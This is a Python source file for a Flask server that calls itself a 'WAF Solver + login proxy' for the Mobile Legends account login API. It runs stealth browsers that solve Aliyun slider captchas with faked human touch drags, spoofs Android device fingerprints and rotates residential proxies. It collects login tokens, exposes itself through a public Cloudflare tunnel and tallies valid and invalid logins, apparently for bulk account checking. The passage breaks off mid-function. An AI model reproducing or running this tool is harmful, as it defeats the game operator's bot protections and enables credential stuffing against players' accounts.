# -*- coding: utf-8 -*-
# author: Tyraaah
"""
hostserver.py — WAF Solver + login proxy
HARDCODED PORT 5556.
Optimized for residential proxies (increased timeouts, pool reduced to 3).
Auto-exposes itself via Cloudflare Quick Tunnel (TryCloudflare).
"""
import os
try:
    from xvfbwrapper import Xvfb
    if not os.environ.get("DISPLAY"):
        vdisplay = Xvfb(width=1280, height=1024, colordepth=24)
        vdisplay.start()
        nd = getattr(vdisplay, "new_display", None)
        if nd is None:
            nd = ":99"
        # xvfbwrapper may return int display number
        if isinstance(nd, int):
            nd = f":{nd}"
        os.environ["DISPLAY"] = str(nd)
        print(f"  * Xvfb DISPLAY={os.environ['DISPLAY']}", flush=True)
except Exception as _xvfb_err:
    print(f"[!] Xvfb: {_xvfb_err}", flush=True)
import asyncio
import hashlib, json, sys, time, random, string, threading, uuid, os, re, tempfile, shutil, subprocess, gzip, queue, math, asyncio
from collections import deque as _deque
from urllib.parse import urlparse as _urlparse
from flask import Flask, Response, request, jsonify
from urllib.parse import quote as _url_quote
from datetime import datetime
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding='utf-8', errors='backslashreplace')
    except Exception:
        pass

try:
    from curl_cffi.requests import Session
except ImportError:
    print("[!] pip install curl_cffi flask"); sys.exit(1)

try:
    from cloakbrowser import launch_async
    _HAS_BROWSER = True
except ImportError:
    _HAS_BROWSER = False
    print("[!] cloakbrowser not installed — /api/waf and /api/login will return 502 until you `pip install cloakbrowser`", flush=True)

app = Flask(__name__)

LOGIN_URL  = 'https://accountmtapi.mobilelegends.com'
LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail'
MONITOR_KEY = 'ABCD1234'
HERE = os.path.dirname(os.path.abspath(__file__))

# ─── HARDCODED PORT 5556 ───
PORT = 5556
# ───────────────────────────

# ─── PUBLIC TUNNEL (Cloudflare Quick Tunnel) ───
PUBLIC_URL_FILE = os.path.abspath(os.path.join(HERE, 'public_url.txt'))
_tunnel_proc = None
_tunnel_url = None
_tunnel_lock = threading.Lock()


def _start_public_tunnel(port):
    """
    Start a Cloudflare Quick Tunnel (TryCloudflare) that exposes http://localhost:PORT
    to a public https://<random>.trycloudflare.com URL.

    Requires the `cloudflared` binary to be installed and on PATH.
    Returns the public URL string, or None on failure.
    """
    global _tunnel_proc, _tunnel_url

    with _tunnel_lock:
        if _tunnel_url:
            return _tunnel_url

        cf = shutil.which("cloudflared") or shutil.which("cloudflared.exe")
        if not cf:
            print("  \033[91m* cloudflared binary not found on PATH.\033[0m", flush=True)
            print("    Install it, then restart this script:", flush=True)
            print("      Windows :  winget install --id Cloudflare.cloudflared", flush=True)
            print("      macOS   :  brew install cloudflared", flush=True)
            print("      Linux   :  https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/downloads/", flush=True)
            print(f"    Manual alternative: cloudflared tunnel --url http://localhost:{port}", flush=True)
            return None

        print(f"  \033[96m* Starting Cloudflare Quick Tunnel → localhost:{port} ...\033[0m", flush=True)
        try:
            proc = subprocess.Popen(
                [cf, "tunnel", "--url", f"http://localhost:{port}", "--no-autoupdate"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1,
                encoding="utf-8",
                errors="replace",
            )
        except Exception as e:
            print(f"  \033[91m* Failed to start cloudflared: {e}\033[0m", flush=True)
            return None

        _tunnel_proc = proc
        ready = threading.Event()
        url_holder = {"url": None}

        def _reader():
            pat = re.compile(r"https://[a-zA-Z0-9-]+\.trycloudflare\.com")
            for line in proc.stdout:
                if url_holder["url"]:
                    continue
                m = pat.search(line)
                if m:
                    url_holder["url"] = m.group(0)
                    print(
                        f"\n  \033[92m* PUBLIC URL: {m.group(0)}\033[0m\n",
                        flush=True,
                    )
                    try:
                        with open(PUBLIC_URL_FILE, "w", encoding="utf-8") as f:
                            f.write(m.group(0) + "\n")
                    except Exception:
                        pass
                    ready.set()

        threading.Thread(target=_reader, daemon=True, name="cf-tunnel-reader").start()

        # Wait up to 25s for a URL
        if not ready.wait(timeout=25):
            print("  \033[93m* cloudflared started but no URL yet.\033[0m", flush=True)
            print("    If it never appears, run manually in another terminal:", flush=True)
            print(f"      cloudflared tunnel --url http://localhost:{port}", flush=True)
            return None

        _tunnel_url = url_holder["url"]
        return _tunnel_url
# ───────────────────────────────────────────────

CYCLE_EVERY = int(os.getenv("WAF_CYCLE_EVERY", "100"))
_cycle_count = 0
_cycle_lock = threading.Lock()

STAGING_SLIDER_DIST = int(os.getenv("WAF_STAGING_SLIDER_DIST", "0"))

def _bump_cycle():
    global _cycle_count
    with _cycle_lock:
        _cycle_count += 1
        return _cycle_count, (_cycle_count % CYCLE_EVERY == 0)

def _reset_cycle():
    global _cycle_count
    with _cycle_lock:
        old = _cycle_count
        _cycle_count = 0
        return old

# ══════════════════════════════════════════════════════════════════════════
#  PROXY HELPERS
# ══════════════════════════════════════════════════════════════════════════


def _split_proxy(proxy_str):
    """
    Parse any common residential/datacenter form into parts.
    Returns dict: scheme, host, port, username, password (decoded) or None.
    Supports:
      user:pass@host:port
      host:port:user:pass
      user:pass:host:port
      http(s)://user:pass@host:port
      socks5://...
      host:port
    Password may contain +, @ (only last @ splits), etc.
    """
    from urllib.parse import unquote
    if not proxy_str:
        return None
    s = str(proxy_str).strip()
    if not s:
        return None
    for sep in (" ", "\t", ",", "|", ";"):
        if sep in s:
            s = s.split(sep)[0].strip()
    if not s:
        return None

    scheme = "http"
    lower = s.lower()
    for pre in ("http://", "https://", "socks5://", "socks4://", "socks5h://"):
        if lower.startswith(pre):
            scheme = pre.split("://", 1)[0]
            if scheme == "socks5h":
                scheme = "socks5"
            s = s[len(pre):]
            break

    user = pw = host = port = None

    if "@" in s:
        creds, hostport = s.rsplit("@", 1)
        if ":" not in hostport:
            return None
        host, port = hostport.rsplit(":", 1)
        if not str(port).isdigit():
            # oxylabs-style missing port → default 7777 for known hosts
            if "oxylabs" in hostport.lower() or "pr." in hostport.lower():
                host, port = hostport, "7777"
            else:
                return None
        if ":" in creds:
            user, pw = creds.split(":", 1)
        else:
            user, pw = creds, ""
    else:
        parts = s.split(":")
        if len(parts) >= 4 and parts[1].isdigit():
            # host:port:user:pass
            host, port, user = parts[0], parts[1], parts[2]
            pw = ":".join(parts[3:])
        elif len(parts) >= 4 and parts[-1].isdigit():
            # user:pass:host:port  (pass may contain ':')
            port = parts[-1]
            host = parts[-2]
            user = parts[0]
            pw = ":".join(parts[1:-2])
        elif len(parts) == 2 and parts[1].isdigit():
            host, port = parts[0], parts[1]
            user, pw = "", ""
        else:
            return None

    if not host or not port or not str(port).isdigit():
        return None

    return {
        "scheme": scheme,
        "host": host.strip(),
        "port": int(port),
        "username": unquote(user) if user else "",
        "password": unquote(pw) if pw else "",
    }


def _normalize_proxy(proxy_str):
    """URL form for curl_cffi. Prefer raw password (+ kept) for residential auth."""
    from urllib.parse import quote
    parts = _split_proxy(proxy_str)
    if not parts:
        return None
    scheme = parts["scheme"]
    host, port = parts["host"], parts["port"]
    user, pw = parts["username"], parts["password"]
    if user or pw:
        # keep + and most specials; only encode truly reserved
        user_e = quote(user, safe="+-_.=%")
        pw_e = quote(pw, safe="+-_.=%")
        return f"{scheme}://{user_e}:{pw_e}@{host}:{port}"
    return f"{scheme}://{host}:{port}"


def _parse_proxy_for_browser(proxy_str):
    """Playwright/cloakbrowser proxy dict — username/password MUST be decoded raw."""
    parts = _split_proxy(proxy_str)
    if not parts:
        return None
    scheme = parts["scheme"] if parts["scheme"] in ("http", "https", "socks5", "socks4") else "http"
    cfg = {"server": f"{scheme}://{parts['host']}:{parts['port']}"}
    if parts["username"]:
        cfg["username"] = parts["username"]
    if parts["password"] or parts["username"]:
        cfg["password"] = parts["password"]
    return cfg


def _make_proxy_dict(proxy_str):
    url = _normalize_proxy(proxy_str)
    if not url:
        return None
    return {"http": url, "https": url}


# ══════════════════════════════════════════════════════════════════════════
#  TOKEN SAVE / PROXIES / DEVICES
# ══════════════════════════════════════════════════════════════════════════
TOKEN_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'tokens.txt')
_token_file_lock = threading.Lock()
_token_save_queue = queue.Queue()

def _token_save_worker():
    while True:
        try:
            token_data = _token_save_queue.get()
        except Exception:
            continue
        try:
            atoken = token_data.get('u_atoken', '')
            asig = token_data.get('u_asig', '')
            if not asig:
                continue
            url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
            with _token_file_lock:
                with open(TOKEN_FILE, 'a', encoding='utf-8') as f:
                    f.write(url + '\n')
            _register_token_url(asig, url)
        except Exception as e:
            print(f"  \033[91m* Token save failed: {e}\033[0m", flush=True)
        finally:
            try:
                _token_save_queue.task_done()
            except Exception:
                pass

threading.Thread(target=_token_save_worker, daemon=True, name="token-save").start()

def _save_token_url(token_data):
    try:
        if token_data.get('u_asig'):
            _token_save_queue.put_nowait(token_data)
    except queue.Full:
        pass

PROXIES = []

def _load_proxies(path):
    global PROXIES
    try:
        with open(path, 'r') as f:
            raw = [line.strip() for line in f if line.strip()]
        seen = set()
        for p in raw:
            if p not in seen:
                seen.add(p)
                PROXIES.append(f"http://{p}")
        print(f"  \033[93m* Loaded {len(PROXIES)} unique proxies from {path}\033[0m", flush=True)
    except FileNotFoundError:
        print(f"  \033[91m* Proxy file not found: {path}\033[0m", flush=True)

def _get_proxy():
    if not PROXIES:
        return None
    p = random.choice(PROXIES)
    return {'http': p, 'https': p}

DEVICES = [
    {'model':'SM-A055F','build':'AP3A.240905.015.A2','ver':'15','imp':'chrome','cv':'131.0.6778.200','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'SM-A155F','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'128.0.6613.146','brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'SM-G990B','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'126.0.6478.188','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'Pixel 7', 'build':'AP2A.240905.003',   'ver':'14','imp':'chrome','cv':'130.0.6723.116','brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'Pixel 8', 'build':'AP3A.241005.015',   'ver':'15','imp':'chrome','cv':'131.0.6778.135','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'Redmi Note 12','build':'TP1A.220624.014','ver':'13','imp':'chrome','cv':'124.0.6367.179','brand':'"Chromium";v="124","Not-A.Brand";v="99"'},
    {'model':'Redmi Note 13','build':'UKQ1.231108.001','ver':'14','imp':'chrome','cv':'129.0.6668.100','brand':'"Chromium";v="129","Not=A?Brand";v="8"'},
    {'model':'POCO X5',  'build':'UKQ1.230917.001',  'ver':'14','imp':'chrome','cv':'127.0.6533.103','brand':'"Chromium";v="127","Not)A;Brand";v="99"'},
    {'model':'POCO F5',  'build':'UKQ1.230917.001',  'ver':'14','imp':'chrome','cv':'125.0.6422.165','brand':'"Chromium";v="125","Not.A/Brand";v="24"'},
    {'model':'vivo Y36', 'build':'TP1A.220624.014',  'ver':'13','imp':'chrome','cv':'123.0.6312.118','brand':'"Chromium";v="123","Not:A-Brand";v="8"'},
    {'model':'vivo V29', 'build':'UP1A.231005.007',  'ver':'14','imp':'chrome','cv':'130.0.6723.86', 'brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'OPPO A78', 'build':'TP1A.220624.014',  'ver':'13','imp':'chrome','cv':'126.0.6478.122','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'realme 11','build':'UKQ1.231108.001',  'ver':'14','imp':'chrome','cv':'128.0.6613.88', 'brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'Samsung Galaxy A54','build':'UP1A.231005.007','ver':'14','imp':'chrome','cv':'129.0.6668.70','brand':'"Chromium";v="129","Not=A?Brand";v="8"'},
    {'model':'Infinix Note 30','build':'TP1A.220624.014','ver':'13','imp':'chrome','cv':'124.0.6367.113','brand':'"Chromium";v="124","Not-A.Brand";v="99"'},
    {'model':'Tecno Spark 10','build':'TP1A.220624.014','ver':'12','imp':'chrome','cv':'122.0.6261.119','brand':'"Chromium";v="122","Not(A:Brand";v="24"'},
]

def _make_ua(dev):
    return (f"Mozilla/5.0 (Linux; Android {dev['ver']}; {dev['model']} "
            f"Build/{dev['build']}; wv) AppleWebKit/537.36 (KHTML, like Gecko) "
            f"Version/4.0 Chrome/{dev['cv']} Mobile Safari/537.36;UniWebView;mtakit")

def _make_sec_headers(dev):
    return {
        'Sec-Ch-Ua':          f'{dev["brand"]}',
        'Sec-Ch-Ua-Mobile':   '?1',
        'Sec-Ch-Ua-Platform': '"Android"',
        'Sec-Ch-Ua-Full-Version': dev['cv'],
        'Sec-Ch-Ua-Model':    f'"{dev["model"]}"',
        'Sec-Ch-Ua-Platform-Version': f'"{dev["ver"]}.0.0"',
    }

waf_sessions = {}
waf_sessions_lock = threading.Lock()

def _store_session(sid, dev, proxy, ua, sess):
    with waf_sessions_lock:
        waf_sessions[sid] = {'dev': dev, 'proxy': proxy, 'ua': ua, 'sess': sess, 'ts': time.time()}
        if len(waf_sessions) > 32:
            now = time.time()
            expired = [k for k, v in waf_sessions.items() if now - v['ts'] > 300]
            for k in expired:
                del waf_sessions[k]

TOKEN_EXPIRY = 120
lock        = threading.Lock()
token_pool  = _deque()
used_sigs   = set()
known_sigs  = set()
total_ok    = 0
total_fail  = 0
total_valid   = 0
total_invalid = 0
t_start     = time.time()
logs        = _deque(maxlen=200)

consumer_stats = {}
consumer_lock  = threading.Lock()

TIMEOUT_WATCHDOG = int(os.getenv("WAF_TIMEOUT_WATCHDOG", "6"))
DEAD_BATCH_THRESHOLD = int(os.getenv("WAF_DEAD_BATCH", "40"))
DEAD_BATCH_WINDOW = float(os.getenv("WAF_DEAD_BATCH_WINDOW", "180"))
WATCHDOG_COOLDOWN = float(os.getenv("WAF_WATCHDOG_COOLDOWN", "30"))
_consecutive_timeouts = 0
_timeout_lock = threading.Lock()
_last_watchdog_reset = 0.0
_dead_streak = 0
_dead_ok_since_reset = 0
_dead_first_ts = 0.0
_dead_lock = threading.Lock()

_kill_gen = 0
_kill_gen_lock = threading.Lock()

def _bump_kill_gen():
    global _kill_gen
    with _kill_gen_lock:
        _kill_gen += 1
        return _kill_gen

def _current_kill_gen():
    with _kill_gen_lock:
        return _kill_gen

def _watchdog_reset():
    _bump_kill_gen()
    _reset_cycle()
    with pending_logins_lock:
        dropped = len(pending_logins)
        _solving_sids = {e.get('id') for e in pending_logins.values()
                         if e.get('status') == 'solving'}
        pending_logins.clear()
    with waf_sessions_lock:
        if _solving_sids:
            for k in [k for k in waf_sessions if k not in _solving_sids]:
                del waf_sessions[k]
        else:
            waf_sessions.clear()
    drained = 0
    while not _PREFETCH_QUEUE.empty():
        try:
            _PREFETCH_QUEUE.get_nowait()
            drained += 1
        except Exception:
            break
    print(f"  \033[93m* WATCHDOG RESET * dropped={dropped} drained={drained}\033[0m", flush=True)
    try:
        _log(f"watchdog reset: dropped={dropped} drained={drained}")
    except Exception:
        pass

def _record_timeout():
    global _consecutive_timeouts, _last_watchdog_reset
    with _timeout_lock:
        _consecutive_timeouts += 1
        streak = _consecutive_timeouts
        now = time.time()
        if streak < TIMEOUT_WATCHDOG:
            return False
        if now - _last_watchdog_reset < WATCHDOG_COOLDOWN:
            return False
        _last_watchdog_reset = now
        _consecutive_timeouts = 0
    print(f"  \033[93m* WATCHDOG: {streak} consecutive timeouts * reset, continuing\033[0m", flush=True)
    _watchdog_reset()
    return True

def _record_alive():
    global _consecutive_timeouts
    with _timeout_lock:
        _consecutive_timeouts = 0

def record_login_verdict(kind):
    global _dead_streak, _dead_ok_since_reset, _dead_first_ts
    now = time.time()
    with _dead_lock:
        if kind == "valid":
            _dead_ok_since_reset += 1
            _dead_streak = 0
            _dead_first_ts = 0.0
            return False
        if kind != "invalid":
            return False
        _dead_streak += 1
        if _dead_first_ts == 0.0:
            _dead_first_ts = now
        streak = _dead_streak
        ok = _dead_ok_since_reset
        span = now - _dead_first_ts
    if ok > 0:
        return False
    if streak < DEAD_BATCH_THRESHOLD:
        return False
    if span > DEAD_BATCH_WINDOW:
        return False
    with _dead_lock:
        if _dead_ok_since_reset > 0:
            return False
        _dead_streak = 0
        _dead_first_ts = 0.0
    print(f"  \033[91m* DEAD BATCH: {streak} INVALID in {span:.0f}s with 0 VALID * resetting\033[0m", flush=True)
    try:
        _log(f"dead batch detected: {streak} invalid / {span:.0f}s", False)
    except Exception:
        pass
    _watchdog_reset()
    return True

pending_logins = {}
pending_logins_lock = threading.RLock()

def _track_consumer(ip):
    with consumer_lock:
        if ip not in consumer_stats:
            consumer_stats[ip] = {'count': 0, 'first': time.time(), 'last': 0}
        consumer_stats[ip]['count'] += 1
        consumer_stats[ip]['last'] = time.time()

_token_url_map      = {}
_token_url_map_lock = threading.Lock()

def _register_token_url(asig, url_line):
    with _token_url_map_lock:
        _token_url_map[asig] = url_line

def _cleanup_expired_tokens():
    while True:
        try:
            time.sleep(10)
            now = time.time()
            expired_sigs = set()
            with lock:
                active_sigs = {t.get('u_asig', '') for t in token_pool}
                _used_snap = set(used_sigs)
            with _token_url_map_lock:
                sigs_to_check = list(_token_url_map.keys())
            for sig in sigs_to_check:
                if sig in _used_snap or sig not in active_sigs:
                    expired_sigs.add(sig)
            if not expired_sigs:
                continue
            with _token_file_lock:
                if not os.path.exists(TOKEN_FILE):
                    continue
                with open(TOKEN_FILE, 'r', encoding='utf-8') as f:
                    lines = f.readlines()
                new_lines = []
                removed = 0
                for line in lines:
                    line_stripped = line.strip()
                    if not line_stripped:
                        continue
                    m = re.search(r'u_asig=([^&\s]+)', line_stripped)
                    if m and m.group(1) in expired_sigs:
                        removed += 1
                        continue
                    new_lines.append(line)
                if removed > 0:
                    with open(TOKEN_FILE, 'w', encoding='utf-8') as f:
                        f.writelines(new_lines)
                    _log(f"* Cleaned {removed} expired tokens from file", True)
            with _token_url_map_lock:
                for sig in expired_sigs:
                    _token_url_map.pop(sig, None)
        except Exception as e:
            print(f"  \033[91m* Token cleanup error: {e}\033[0m", flush=True)

threading.Thread(target=_cleanup_expired_tokens, daemon=True).start()

def _log(msg, ok=True):
    logs.append({'ts': datetime.now().strftime('%H:%M:%S'), 'msg': msg, 'ok': ok})


# ══════════════════════════════════════════════════════════════════════════
#  BROWSER POOL — 10 reusable cloakbrowser instances
#  Reuse by default. On non-proxy browser death → close that slot → spawn 1.
# ══════════════════════════════════════════════════════════════════════════
WAF_FETCH_URL       = 'https://accountmtapi.mobilelegends.com/'
WARM_SIZE           = int(os.environ.get('WAF_WARM_PAGES', '10'))
WARM_REBUILD_USE    = int(os.environ.get('WAF_WARM_REBUILD', '20'))
POLL_INTERVAL_S     = float(os.environ.get('WAF_POLL_INTERVAL', '0.08'))
WAF_FETCH_TIMEOUT_S = int(os.environ.get('WAF_SOLVE_TIMEOUT', '150'))
FETCH_TIMEOUT_MS    = int(os.environ.get('WAF_FETCH_TIMEOUT_MS', '120000'))
_DEBUG = os.environ.get('WAF_DEBUG', '1') != '0'
def dbg(m):
    if _DEBUG: print(f"  DBG {m}", flush=True)

_waf_loop         = None
_waf_loop_ready   = threading.Event()
_warm_queue   = None
_warm_init    = None
_warm_browser = None

_browser_pool      = []   # list of live browser objects
_browser_pool_lock = threading.Lock()
MAX_POOL_BROWSERS  = int(os.environ.get('WAF_POOL_SIZE', '10'))
_pool_spawn_lock   = asyncio.Lock() if False else None  # set after loop
_pool_ready_event  = threading.Event()
_pool_stats = {"acq": 0, "reuse": 0, "spawn": 0, "kill": 0, "size": 0}

# Errors that mean THIS browser is dead (not the user's proxy)
_BROWSER_DEAD_MARKERS = (
    "targetclosed", "target closed", "browser has been closed",
    "context has been closed", "page has been closed",
    "protocol error", "connection closed", "session closed",
    "browser closed", "chromium", "pipe closed",
    "execution context was destroyed", "frame was detached",
    "not opened", "browser_not_available",
)
# Errors that are proxy-side — do NOT kill the pool browser for these
_PROXY_ERR_MARKERS = (
    "badproxy", "bad_proxy", "proxy_error", "proxyerror",
    "proxy_failed", "proxy_timeout", "proxy_dead", "proxydead",
    "407", "proxy_ctx", "proxy_dead_or_timeout", "err_proxy",
    "tunnel", "proxy authentication",
)

def _is_browser_dead_error(msg):
    s = (msg or "").lower()
    if any(m in s for m in _PROXY_ERR_MARKERS):
        return False
    return any(m in s for m in _BROWSER_DEAD_MARKERS) or (
        "fetch" in s and "fail" in s and "proxy" not in s
    )

def _ensure_waf_loop():
    global _waf_loop
    with threading.Lock():
        if _waf_loop is not None:
            return _waf_loop
        _waf_loop = asyncio.new_event_loop()
        def _run():
            asyncio.set_event_loop(_waf_loop)
            _waf_loop_ready.set()
            _waf_loop.run_forever()
        threading.Thread(target=_run, daemon=True, name="waf-loop").start()
        _waf_loop_ready.wait(timeout=5)
        return _waf_loop

async def _spawn_browser():
    """Launch exactly one new cloakbrowser instance."""
    b = await launch_async(headless=False, humanize=True)
    _pool_stats["spawn"] += 1
    return b

async def _close_browser_safe(browser):
    try:
        await browser.close()
    except Exception:
        pass
    _pool_stats["kill"] += 1

async def _ensure_pool_size():
    """Top up pool to MAX_POOL_BROWSERS. Call on loop."""
    while True:
        with _browser_pool_lock:
            need = MAX_POOL_BROWSERS - len(_browser_pool)
            size = len(_browser_pool)
        _pool_stats["size"] = size
        if need <= 0:
            break
        try:
            b = await _spawn_browser()
            with _browser_pool_lock:
                if len(_browser_pool) < MAX_POOL_BROWSERS:
                    _browser_pool.append(b)
                else:
                    await _close_browser_safe(b)
        except Exception as e:
            print(f"  \033[91m* pool spawn err: {e}\033[0m", flush=True)
            await asyncio.sleep(1.0)
            break

async def _init_browser_pool():
    """Prime 10 browsers once. Reuse forever; replace only dead ones."""
    print(f"  \033[96m* Priming browser pool ({MAX_POOL_BROWSERS}) ...\033[0m", flush=True)
    for i in range(MAX_POOL_BROWSERS):
        try:
            b = await _spawn_browser()
            with _browser_pool_lock:
                _browser_pool.append(b)
            print(f"  \033[92m* pool browser {i+1}/{MAX_POOL_BROWSERS} ready\033[0m", flush=True)
        except Exception as e:
            print(f"  \033[91m* pool prime {i+1} failed: {e}\033[0m", flush=True)
    with _browser_pool_lock:
        n = len(_browser_pool)
    _pool_stats["size"] = n
    _pool_ready_event.set()
    print(f"  \033[92m* Browser pool live: {n}/{MAX_POOL_BROWSERS}\033[0m", flush=True)

def _start_pool_in_background():
    loop = _ensure_waf_loop()
    async def _boot():
        await _init_browser_pool()
    asyncio.run_coroutine_threadsafe(_boot(), loop)

async def _get_pool_browser():
    """Acquire a reusable browser. Never leave pool empty if spawn works."""
    _pool_stats["acq"] += 1
    with _browser_pool_lock:
        if _browser_pool:
            _pool_stats["reuse"] += 1
            return _browser_pool.pop()
    # empty — spawn one
    try:
        return await _spawn_browser()
    except Exception as e:
        raise RuntimeError(f"pool_empty_spawn_failed:{e}")

def _return_pool_browser(browser, is_broken=False, reason=""):
    """
    Return browser to pool, or destroy + schedule replacement if broken
    (browser-level error only; proxy errors must pass is_broken=False).
    """
    if browser is None:
        return
    if is_broken or _is_browser_dead_error(reason):
        print(f"  \033[93m* pool kill browser reason={str(reason)[:80]}\033[0m", flush=True)
        try:
            loop = _ensure_waf_loop()
            asyncio.run_coroutine_threadsafe(_close_browser_safe(browser), loop)
        except Exception:
            pass
        # respawn one in background to keep pool at target size
        try:
            loop = _ensure_waf_loop()
            async def _respawn():
                await _ensure_pool_size()
            asyncio.run_coroutine_threadsafe(_respawn(), loop)
        except Exception:
            pass
        return
    with _browser_pool_lock:
        if len(_browser_pool) < MAX_POOL_BROWSERS:
            _browser_pool.append(browser)
            _pool_stats["size"] = len(_browser_pool)
            return
    # over capacity
    try:
        loop = _ensure_waf_loop()
        asyncio.run_coroutine_threadsafe(_close_browser_safe(browser), loop)
    except Exception:
        pass

async def _make_warm_page(browser, wid=0):
    ctx = await browser.new_context(has_touch=True)
    page = await ctx.new_page()
    page.set_default_timeout(120000)
    try:
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=120000)
    except Exception as e:
        dbg(f"w{wid} goto failed: {str(e)[:120]}")
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=6000)
        dbg(f"w{wid} WAF slider appeared on load")
        ok, reason = await _solve_waf_in_page(page, ctx, wid)
        dbg(f"w{wid} pre-solve on make: {reason}")
        if ok:
            await asyncio.sleep(0.5)
    except Exception:
        pass
    for _ in range(20):
        try:
            has_waf = await page.evaluate(
                "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if not has_waf:
                break
        except Exception:
            break
        await asyncio.sleep(0.3)
    dbg(f"w{wid} page ready")
    return (ctx, page, wid, 0)

async def _init_warm_pool():
    global _warm_queue, _warm_browser, _warm_init
    if _warm_queue is not None:
        return
    # warm pages share ONE browser from the pool for contexts only if available
    try:
        _warm_browser = await _get_pool_browser()
    except Exception:
        _warm_browser = await _spawn_browser()
    _warm_queue = asyncio.Queue()
    _warm_init = asyncio.Event()
    async def _prime():
        n = min(WARM_SIZE, 5)  # contexts, not extra chromes
        for wid in range(n):
            try:
                item = await _make_warm_page(_warm_browser, wid)
                _warm_queue.put_nowait(item)
            except Exception as e:
                print(f"  \033[91m* warm prime err w{wid}: {e}\033[0m", flush=True)
        _warm_init.set()
        print(f"  \033[92m* Warm contexts ready ({n}) on shared browser\033[0m", flush=True)
    asyncio.ensure_future(_prime())


async def _acquire_warm():
    if _warm_queue is None:
        await _init_warm_pool()
    try:
        await asyncio.wait_for(_warm_init.wait(), timeout=30)
    except asyncio.TimeoutError:
        pass
    try:
        return await asyncio.wait_for(_warm_queue.get(), timeout=30)
    except asyncio.TimeoutError:
        return await _make_warm_page(_warm_browser, 0)

async def _rearm(ctx, page, wid, uses):
    try:
        if uses + 1 >= WARM_REBUILD_USE:
            try: await ctx.close()
            except Exception: pass
            _warm_queue.put_nowait(await _make_warm_page(_warm_browser, wid))
            return
        await page.goto("about:blank", wait_until="commit", timeout=15000)
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=120000)
        try:
            has_slider = await page.evaluate(
                "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if has_slider:
                ok, reason = await _solve_waf_in_page(page, ctx, wid)
                dbg(f"w{wid} rearm pre-solve: {reason}")
                if ok:
                    await asyncio.sleep(0.5)
        except Exception:
            pass
        for _ in range(20):
            try:
                still = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                if not still:
                    break
            except Exception:
                break
            await asyncio.sleep(0.3)
        _warm_queue.put_nowait((ctx, page, wid, uses + 1))
    except Exception:
        try: await ctx.close()
        except Exception: pass
        try:
            _warm_queue.put_nowait(await _make_warm_page(_warm_browser, wid))
        except Exception:
            pass

def _spawn_rearm(ctx, page, wid, uses):
    asyncio.ensure_future(_rearm(ctx, page, wid, uses))

FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

def _abortable_fetch_js(body, var_name="__loginPromise",
                        abort_var="__loginAbort", timeout_ms=None):
    if timeout_ms is None:
        timeout_ms = FETCH_TIMEOUT_MS
    return (
        f"(()=>{{"
        f"try{{if(window.{abort_var})window.{abort_var}.abort();}}catch(e){{}}"
        f"const ctl=new AbortController();"
        f"window.{abort_var}=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort();}}catch(e){{}}}},{timeout_ms});"
        f"window.{var_name}=fetch('{WAF_FETCH_URL}',{{method:'POST',credentials:'include',"
        f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm));"
        f"}})();"
    )

def _abort_js(var_name, abort_var):
    return (f"()=>{{try{{if(window.{abort_var})window.{abort_var}.abort()}}"
            f"catch(e){{}};"
            f"try{{delete window.{var_name}}}catch(e){{}};"
            f"try{{delete window.{abort_var}}}catch(e){{}}}}")

async def _collect_cookies(ctx):
    cookies = {}
    try:
        for ck in await ctx.cookies():
            cookies[ck['name']] = ck['value']
    except Exception:
        pass
    return cookies

async def _dispatch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y),
                            "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    try:
        await cdp.send("Input.dispatchTouchEvent",
                       {"type": etype, "touchPoints": pts})
    except Exception:
        pass

async def _human_drag(ctx, page, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        acc_end = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > acc_end:
                x = acc_end
                break
            pts.append({"x": x, "d": R(6, 12)})
        nf = 4 + int(random.random() * 3)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1:
                break
            x += step
            pts.append({"x": x, "d": R(2, 5)})
        pts.append({"x": dist + R(1.5, 3), "d": R(6, 11)})
        pts.append({"x": dist + R(-1, 1),   "d": R(5, 9)})
        pts.append({"x": dist,              "d": R(3, 6)})
        await _dispatch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
